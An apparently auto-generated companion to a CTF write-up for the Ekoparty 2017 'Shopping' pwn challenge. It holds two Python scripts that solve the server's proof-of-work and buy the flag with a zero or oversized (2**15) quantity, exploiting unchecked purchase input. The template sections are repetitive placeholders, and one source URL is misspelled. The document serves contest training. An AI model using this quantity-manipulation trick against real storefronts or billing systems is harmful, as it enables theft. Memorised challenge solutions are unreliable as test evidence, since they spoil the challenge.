# Shopping (Pwn, 352p, 90 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6C7254A84CEF6D52`
> Repository: p4-team/ctf
> Original path: 2017-09-17-ekoparty/shopping_pwn/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-09-17-ekoparty/shopping_pwn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2017 09 17 Ekoparty
**Difficulty:** 

## Description

Public 2017 09 17 ekoparty write-up for Shopping (Pwn, 352p, 90 solved).

## Concept

Public 2017 09 17 ekoparty write-up for Shopping (Pwn, 352p, 90 solved).

## Objective

Reproduce the documented solution for Shopping (Pwn, 352p, 90 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

netcat, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Welcome to Ekoparty shopping Center
Feel free to buy up to 5 items that you may like
Use wisely your coins, have fun!

You have 50 coins
What do you wanna buy today?
1. t-shirt		10
2. short		20
3. stickers		1
4. flag			?

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import hashlib
import re

import os

from crypto_commons.netcat.netcat_commons import nc, send, interactive

def PoW(task):
    while True:
        data = os.urandom(10)
        if hashlib.sha1(data).hexdigest()[0:6] == task:
            return data

def main():
    url = "shopping.ctf.site"
    port = 21111
    s = nc(url, port)
    data = s.recv(9999)
    task = re.findall("== (.*)", data)[0]
    send(s, PoW(task))
    print(s.recv(9999))
    send(s, "4")
    print(s.recv(9999))
    send(s, "0")
    print(s.recv(9999))
    interactive(s)

main()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import hashlib
import re

import os

from crypto_commons.netcat.netcat_commons import nc, send, interactive

def PoW(task):
    while True:
        data = os.urandom(10)
        if hashlib.sha1(data).hexdigest()[0:6] == task:
            return data

def main():
    url = "shopping.ctf.site"
    port = 22222
    s = nc(url, port)
    data = s.recv(9999)
    task = re.findall("== (.*)", data)[0]
    send(s, PoW(task))
    print(s.recv(9999))
    send(s, "4")
    print(s.recv(9999))
    send(s, str(2 ** 15))
    print(s.recv(9999))
    interactive(s)

main()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2017-09-17-ekoparty/shopping_pwn/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-09-17-ekoparty/shopping_pwn/README.md
- Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-09-17-ekoparty/shopwn_pwn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
